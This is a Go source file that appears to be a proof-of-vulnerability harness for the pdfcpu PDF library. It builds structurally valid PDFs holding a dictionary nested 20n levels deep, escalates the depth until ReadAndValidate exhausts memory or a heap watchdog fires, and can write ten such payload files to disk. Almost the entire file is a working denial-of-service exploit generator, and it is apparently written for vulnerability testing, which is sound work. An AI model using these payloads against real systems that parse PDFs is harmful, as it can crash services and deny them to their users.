// Command pdfcpu-02-nested-dict — A PDF dictionary nested `20n` deep — the dictionary arm of the same object-graph recursion.
//
// Runs the shared go-ttt escalation harness: generate g(n), consume it, and print one line per level
// until the consumer dies or the watchdog fires. Every string the harness prints is fixed by the
// protocol run-all-povs-go.sh greps and build-analysis-summary.py regresses over.
//
//	go run .                  # escalate (what run-all-povs-go.sh does)
//	go run . -emit ../input   # regenerate the committed payloads
package main

import (
	"bytes"
	"flag"
	"fmt"
	"os"
	"path/filepath"
	"runtime"
	"time"

	"github.com/pdfcpu/pdfcpu/pkg/api"
	"github.com/pdfcpu/pdfcpu/pkg/pdfcpu/model"

	"github.com/ssc-fort/go-ttt/escalate"
)

var (
	capGB      = flag.Float64("cap", 4, "abort the run if live heap exceeds this many GB (0 = no watchdog)")
	escalateOn = flag.Bool("escalate", false, "accepted for runner parity; escalation is the default mode")
	emitDir    = flag.String("emit", "", "write g(1..10) to this directory instead of escalating")
)

func main() {
	flag.Parse()
	_ = *escalateOn
	if *emitDir != "" {
		if err := emit(*emitDir); err != nil {
			fmt.Fprintln(os.Stderr, "emit:", err)
			os.Exit(1)
		}
		return
	}
	// Go has no hard heap cap (GOMEMLIMIT is a GC target), so the PoV's own watchdog is the only
	// bound. run-all-povs-go.sh reports a watchdog abort as out-of-memory.
	if *capGB > 0 {
		go heapWatchdog(*capGB, escalate.Abort)
	}
	escalate.Run(escalate.Spec{Generate: generate, Consume: consume})
}

// generate builds g(level): a PDF dictionary nested 20n deep, inside a minimal PDF
func generate(level int) ([]byte, error) {
	n := max(1, level) * 20
	inner := "0"
	for i := 0; i < n; i++ {
		inner = "<< /a " + inner + " >>"
	}
	return pdfWrap([]byte(inner)), nil
}

// consume runs the trigger: api.ReadAndValidate parses the PDF and walks the object graph
func consume(data []byte) error {
	_, err := api.ReadAndValidate(bytes.NewReader(data), model.NewDefaultConfiguration())
	return err
}

// pdfWrap embeds obj as object 4, referenced from the catalog as /X, of a minimal, structurally valid PDF, so
// pdfcpu parses it the way it would a file an attacker sends rather than a bare object.
func pdfWrap(obj []byte) []byte {
	var buf bytes.Buffer
	offsets := []int{}
	buf.WriteString("%PDF-1.7\n")
	add := func(s string) {
		offsets = append(offsets, buf.Len())
		buf.WriteString(s)
	}
	add("1 0 obj\n<< /Type /Catalog /Pages 2 0 R /X 4 0 R >>\nendobj\n")
	add("2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n")
	add("3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 100 100] >>\nendobj\n")
	// The payload is its own indirect object: a parse failure inside it then surfaces as a failure
	// on THAT object rather than making the catalog look truncated.
	add("4 0 obj\n" + string(obj) + "\nendobj\n")
	start := buf.Len()
	fmt.Fprintf(&buf, "xref\n0 %d\n0000000000 65535 f \n", len(offsets)+1)
	for _, off := range offsets {
		fmt.Fprintf(&buf, "%010d 00000 n \n", off)
	}
	fmt.Fprintf(&buf, "trailer\n<< /Size %d /Root 1 0 R >>\nstartxref\n%d\n%%%%EOF\n", len(offsets)+1, start)
	return buf.Bytes()
}

// emit writes g(1..10) into dir, which is how input/ was produced.
func emit(dir string) error {
	for n := 1; n <= 10; n++ {
		b, err := generate(n)
		if err != nil {
			return err
		}
		if err := os.WriteFile(filepath.Join(dir, fmt.Sprintf("nested-dict-%d.pdf", n)), b, 0o644); err != nil {
			return err
		}
	}
	return nil
}

// heapWatchdog reports through report once live heap crosses limitGB. What the parser accumulates
// stays reachable, so the GC reclaims none of it and crossing the cap is terminal.
func heapWatchdog(limitGB float64, report func(string)) {
	limit := uint64(limitGB * (1 << 30))
	for {
		var m runtime.MemStats
		runtime.ReadMemStats(&m)
		if m.HeapAlloc > limit {
			report(fmt.Sprintf("watchdog: live heap passed %.1f GB and is still growing -> would OOM", limitGB))
			return
		}
		time.Sleep(20 * time.Millisecond)
	}
}
